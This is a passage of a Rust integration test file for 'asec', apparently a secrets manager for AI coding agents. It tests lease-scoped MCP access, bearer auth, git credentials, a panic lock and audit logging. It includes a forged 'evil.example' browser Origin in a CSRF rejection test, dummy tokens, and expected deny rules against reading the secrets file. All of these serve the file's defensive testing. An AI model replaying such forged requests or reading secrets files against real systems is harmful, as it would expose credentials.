    // 3. Daemon `/mcp` `secrets_describe` on HIDDEN_KEY returns a tool error, not metadata.
    let desc_payload = serde_json::json!({
        "jsonrpc": "2.0",
        "id": 12,
        "method": "tools/call",
        "params": {
            "name": "secrets_describe",
            "arguments": { "secret_id": "HIDDEN_KEY" },
            "_meta": {
                "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                "io.modelcontextprotocol/clientCapabilities": {}
            }
        }
    });
    let desc_resp = client
        .post(format!("{base}/mcp"))
        .bearer_auth(&lease_token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "tools/call")
        .header("Mcp-Name", "secrets_describe")
        .json(&desc_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(desc_resp.status(), StatusCode::OK);
    let desc_json: serde_json::Value = desc_resp.json().await.unwrap();
    assert_eq!(
        desc_json["result"]["isError"], true,
        "expected isError=true for out-of-scope secret, got: {desc_json}"
    );

    // 4. Standalone `asec mcp serve --transport http` requires Bearer token, blocks browser Origin,
    //    and enforces scoped leases!
    let free_port = {
        let sock = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        sock.local_addr().unwrap().port()
    };
    let mut standalone = Command::new(asec_bin())
        .args([
            "mcp",
            "serve",
            "--transport",
            "http",
            "--port",
            &free_port.to_string(),
        ])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("failed to spawn standalone mcp http server");

    let standalone_url = format!("http://127.0.0.1:{free_port}/mcp");
    let mut ready = false;
    for _ in 0..40 {
        if client
            .post(&standalone_url)
            .json(&list_payload)
            .send()
            .await
            .is_ok()
        {
            ready = true;
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
    }
    assert!(ready, "standalone mcp http server failed to bind");

    // 4a. Unauthenticated request must be rejected with 401.
    let unauth = client
        .post(&standalone_url)
        .header("Accept", "application/json, text/event-stream")
        .json(&list_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(unauth.status(), StatusCode::UNAUTHORIZED);

    // 4b. Browser Origin header must be rejected with 403.
    let csrf = client
        .post(&standalone_url)
        .header("Origin", "https://evil.example")
        .bearer_auth(&lease_token)
        .header("Accept", "application/json, text/event-stream")
        .json(&list_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(csrf.status(), StatusCode::FORBIDDEN);

    // 4c. Scoped lease token succeeds and enforces lease scope on standalone HTTP MCP!
    let authed = client
        .post(&standalone_url)
        .bearer_auth(&lease_token)
        .header("Accept", "application/json, text/event-stream")
        .header("MCP-Protocol-Version", "2026-07-28")
        .header("Mcp-Method", "tools/call")
        .header("Mcp-Name", "secrets_list")
        .json(&list_payload)
        .send()
        .await
        .unwrap();
    assert_eq!(authed.status(), StatusCode::OK);
    let authed_text = authed.text().await.unwrap();
    assert!(authed_text.contains("ALLOWED_KEY"), "got: {authed_text}");
    assert!(
        !authed_text.contains("HIDDEN_KEY"),
        "standalone HTTP MCP leaked HIDDEN_KEY: {authed_text}"
    );

    let _ = standalone.kill();
    let _ = standalone.wait();
    running.shutdown();
    running.wait().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_enforce_profile_allowed_commands_render_panic_and_multi_host_git_credentials() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let secrets_file = dir.path().join(".secrets");
    let db_val = "postgres://u:secret-db-pass-999@localhost/app";
    let gitlab_val = "glpat-secret-gitlab-token-777";
    let gitea_val = "gitea-custom-git-token-888";
    fs::write(
        &secrets_file,
        format!(
            "export DATABASE_URL=\"{db_val}\"\nexport GITLAB_TOKEN=\"{gitlab_val}\"\nexport GITEA_TOKEN=\"{gitea_val}\"\n"
        ),
    )
    .unwrap();

    let run_asec = |args: &[&str]| {
        Command::new(asec_bin())
            .args(args)
            .env("AGENT_SECRETS_HOME", &home)
            .env("AGENT_SECRETS_FILE", &secrets_file)
            .env("AGENT_SECRETS_PORT", "0")
            .env("AGENT_SECRETS_PROXY_PORT", "0")
            .output()
            .expect("failed to execute asec")
    };

    // Configure custom self-hosted Gitea secret with tag=git and basic username.
    assert!(run_asec(&["import"]).status.success());
    assert!(
        run_asec(&[
            "policy",
            "set",
            "GITEA_TOKEN",
            "--hosts",
            "git.internal.example",
            "--tags",
            "git",
            "--inject",
            "basic:deploy-bot"
        ])
        .status
        .success()
    );

    // Create a profile that only allows `/bin/echo` (`echo`).
    assert!(
        run_asec(&[
            "profile",
            "add",
            "echo-only",
            "-s",
            "DATABASE_URL",
            "--mode",
            "env",
            "--allowed-commands",
            "echo"
        ])
        .status
        .success()
    );

    // 1. CLI `exec --profile` rejects disallowed command (`/bin/sh`), allows `echo`.
    let cli_denied = run_asec(&[
        "exec",
        "--profile",
        "echo-only",
        "--",
        "/bin/sh",
        "-c",
        "echo nope",
    ]);
    assert!(
        !cli_denied.status.success(),
        "CLI exec --profile should reject disallowed command"
    );
    let cli_allowed = run_asec(&["exec", "--profile", "echo-only", "--", "/bin/echo", "ok-hi"]);
    assert!(
        cli_allowed.status.success(),
        "CLI exec --profile should allow echo: {}",
        String::from_utf8_lossy(&cli_allowed.stderr)
    );
    assert!(String::from_utf8_lossy(&cli_allowed.stdout).contains("ok-hi"));

    // 2. stdio MCP `secrets_exec` ALSO enforces `profile.allowed_commands` via daemon!
    let mut mcp_child = Command::new(asec_bin())
        .args(["mcp", "serve", "--transport", "stdio"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .env("AGENT_SECRETS_PORT", "0")
        .env("AGENT_SECRETS_PROXY_PORT", "0")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    {
        let mut stdin = mcp_child.stdin.take().unwrap();
        let exec_call = serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "secrets_exec",
                "arguments": {
                    "profile": "echo-only",
                    "command": ["/bin/sh", "-c", "echo denied"]
                },
                "_meta": {
                    "io.modelcontextprotocol/protocolVersion": "2026-07-28",
                    "io.modelcontextprotocol/clientCapabilities": {}
                }
            }
        });
        writeln!(stdin, "{exec_call}").unwrap();
        stdin.flush().unwrap();
    }
    let mcp_out = mcp_child.wait_with_output().unwrap();
    assert!(mcp_out.status.success());
    let mcp_stdout = String::from_utf8_lossy(&mcp_out.stdout);
    assert!(
        mcp_stdout.contains("\"isError\":true") && mcp_stdout.contains("not allowed in profile"),
        "expected stdio MCP profile command denial, got: {mcp_stdout}"
    );

    // 3. `--mode fd` works end-to-end through CLI + daemon without touching disk.
    let fd_out = run_asec(&[
        "exec",
        "-s",
        "DATABASE_URL",
        "--mode",
        "fd",
        "--",
        "/bin/sh",
        "-c",
        "v=$(cat \"$DATABASE_URL\"); printf 'fd=%s|len=%s|echo=%s' \"$DATABASE_URL\" \"${#v}\" \"$v\"",
    ]);
    assert!(
        fd_out.status.success(),
        "fd mode failed: {}",
        String::from_utf8_lossy(&fd_out.stderr)
    );
    let fd_stdout = String::from_utf8_lossy(&fd_out.stdout);
    assert!(fd_stdout.starts_with("fd=/dev/fd/"), "got: {fd_stdout}");
    assert!(fd_stdout.contains(&format!("|len={}|", db_val.len())));
    assert!(!fd_stdout.contains(db_val));
    assert!(fd_stdout.contains("[REDACTED:DATABASE_URL]"));

    // 4. `asec render` and `asec git-credential` obey `asec panic` lock!
    let tpl_file = dir.path().join("db.tpl");
    fs::write(&tpl_file, "url={{secret:DATABASE_URL}}\n").unwrap();
    assert!(run_asec(&["panic"]).status.success());

    let render_panicked = run_asec(&[
        "render",
        "--in",
        tpl_file.to_str().unwrap(),
        "--as-env",
        "CFG_FILE",
        "--",
        "/bin/cat",
        "$CFG_FILE",
    ]);
    assert!(
        !render_panicked.status.success(),
        "asec render must be denied while panic lock is active"
    );

    let mut git_panicked = Command::new(asec_bin())
        .args(["git-credential", "get"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    git_panicked
        .stdin
        .take()
        .unwrap()
        .write_all(b"protocol=https\nhost=gitlab.com\n\n")
        .unwrap();
    let git_panicked_out = git_panicked.wait_with_output().unwrap();
    assert!(
        !git_panicked_out.status.success(),
        "asec git-credential must be denied while panic lock is active"
    );

    assert!(run_asec(&["unpanic"]).status.success());

    // 5. After unpanic, GitLab & custom self-hosted Gitea credentials work and get audited!
    let mut gitlab_cmd = Command::new(asec_bin())
        .args(["git-credential", "get"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    gitlab_cmd
        .stdin
        .take()
        .unwrap()
        .write_all(b"protocol=https\nhost=gitlab.com\n\n")
        .unwrap();
    let gitlab_out = gitlab_cmd.wait_with_output().unwrap();
    assert!(gitlab_out.status.success());
    let gitlab_stdout = String::from_utf8_lossy(&gitlab_out.stdout);
    assert!(gitlab_stdout.contains("username=oauth2"));
    assert!(gitlab_stdout.contains(&format!("password={gitlab_val}")));

    let mut gitea_cmd = Command::new(asec_bin())
        .args(["git-credential", "get"])
        .env("AGENT_SECRETS_HOME", &home)
        .env("AGENT_SECRETS_FILE", &secrets_file)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    gitea_cmd
        .stdin
        .take()
        .unwrap()
        .write_all(b"protocol=https\nhost=git.internal.example\n\n")
        .unwrap();
    let gitea_out = gitea_cmd.wait_with_output().unwrap();
    assert!(gitea_out.status.success());
    let gitea_stdout = String::from_utf8_lossy(&gitea_out.stdout);
    assert!(gitea_stdout.contains("username=deploy-bot"));
    assert!(gitea_stdout.contains(&format!("password={gitea_val}")));

    // 6. `asec doctor --harden-harnesses` outputs Claude Code, Codex, and Cursor guidance.
    let doc_out = run_asec(&["doctor", "--harden-harnesses"]);
    assert!(doc_out.status.success());
    let doc_stdout = String::from_utf8_lossy(&doc_out.stdout);
    assert!(doc_stdout.contains("Claude Code"));
    assert!(doc_stdout.contains("Codex"));
    assert!(doc_stdout.contains("Cursor"));

    // 7. Audit log includes git_credential, exec_profile denial, and verifies cleanly.
    let audit_out = run_asec(&["audit", "--tail", "50", "--json"]);
    assert!(audit_out.status.success());
    let audit_text = String::from_utf8_lossy(&audit_out.stdout);
    assert!(audit_text.contains("\"action\": \"git_credential\""));
    assert!(audit_text.contains("\"action\": \"exec_profile\""));
    assert!(run_asec(&["audit", "--verify"]).status.success());

    let _ = run_asec(&["daemon", "stop"]);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn should_support_config_toml_cli_secrets_file_override_and_custom_doctor_path() {
    let dir = TempDir::new().unwrap();
    let home = dir.path().join("as-home");
    let custom_env = dir.path().join("my-custom.env");
    let override_env = dir.path().join("one-off.env");
    fs::write(
        &custom_env,
        "export CUSTOM_SVC_KEY=\"sk-custom-file-123456\"\n",
    )
    .unwrap();
    fs::write(
        &override_env,
        "export ONEOFF_KEY=\"sk-oneoff-file-654321\"\n",
    )
    .unwrap();

    // 1. Persist custom secrets file and ephemeral ports in config.toml via `asec config set`.
    let set_out = Command::new(asec_bin())
        .args([
            "--home",
            home.to_str().unwrap(),
            "config",
            "set",
            "--secrets-file",
            custom_env.to_str().unwrap(),
            "--http-port",
            "0",
            "--proxy-port",
            "0",
        ])
        .env_remove("AGENT_SECRETS_FILE")
        .env_remove("AGENT_SECRETS_HOME")
        .env_remove("AGENT_SECRETS_PORT")
        .env_remove("AGENT_SECRETS_PROXY_PORT")
        .output()
        .unwrap();
    assert!(
        set_out.status.success(),
        "config set failed: {}",
        String::from_utf8_lossy(&set_out.stderr)
    );

    // 2. Subsequent `asec list` with NO AGENT_SECRETS_FILE env var reads from config.toml!
    let list_out = Command::new(asec_bin())
        .args(["--home", home.to_str().unwrap(), "list", "--json"])
        .env_remove("AGENT_SECRETS_FILE")
        .env_remove("AGENT_SECRETS_HOME")
        .env_remove("AGENT_SECRETS_PORT")
        .env_remove("AGENT_SECRETS_PROXY_PORT")
        .output()
        .unwrap();
    assert!(
        list_out.status.success(),
        "list via config.toml failed: {}",
        String::from_utf8_lossy(&list_out.stderr)
    );
    let list_stdout = String::from_utf8_lossy(&list_out.stdout);
    assert!(list_stdout.contains("CUSTOM_SVC_KEY"), "got: {list_stdout}");
    assert!(!list_stdout.contains("sk-custom-file-123456"));

    // 3. `asec doctor --harden-harnesses` substitutes the actual custom secrets file path
    //    (not hardcoded `~/.secrets`).
    let doc_out = Command::new(asec_bin())
        .args([
            "--home",
            home.to_str().unwrap(),
            "doctor",
            "--harden-harnesses",
        ])
        .env_remove("AGENT_SECRETS_FILE")
        .env_remove("AGENT_SECRETS_HOME")
        .env_remove("AGENT_SECRETS_PORT")
        .env_remove("AGENT_SECRETS_PROXY_PORT")
        .output()
        .unwrap();
    assert!(
        doc_out.status.success(),
        "doctor failed: {}",
        String::from_utf8_lossy(&doc_out.stderr)
    );
    let doc_stdout = String::from_utf8_lossy(&doc_out.stdout);
    let custom_str = custom_env.to_string_lossy();
    assert!(
        doc_stdout.contains(&format!("Read({custom_str})")),
        "doctor should render configured path in Claude deny rules, got:\n{doc_stdout}"
    );
    assert!(
        doc_stdout.contains("**/my-custom.env"),
        "doctor should render configured filename in Cursor hint, got:\n{doc_stdout}"
    );
    assert!(
        !doc_stdout.contains("Read(~/.secrets)"),
        "doctor must not hardcode ~/.secrets when custom secrets file is configured:\n{doc_stdout}"
    );

    // 4. `asec config show --json` reflects the configured file and ports, and `--secrets-file` overrides it.
    let show_override = Command::new(asec_bin())
        .args([
            "--home",
            home.to_str().unwrap(),
            "--secrets-file",
            override_env.to_str().unwrap(),
            "config",
            "show",
            "--json",
        ])
        .env_remove("AGENT_SECRETS_FILE")
        .env_remove("AGENT_SECRETS_HOME")
        .output()
        .unwrap();
    assert!(show_override.status.success());
    let show_json: serde_json::Value = serde_json::from_slice(&show_override.stdout).unwrap();
    assert_eq!(
        show_json["secrets_file"].as_str().unwrap(),
        override_env.to_str().unwrap()
    );

    let _ = Command::new(asec_bin())
        .args(["--home", home.to_str().unwrap(), "daemon", "stop"])
        .env_remove("AGENT_SECRETS_HOME")
        .output();
}
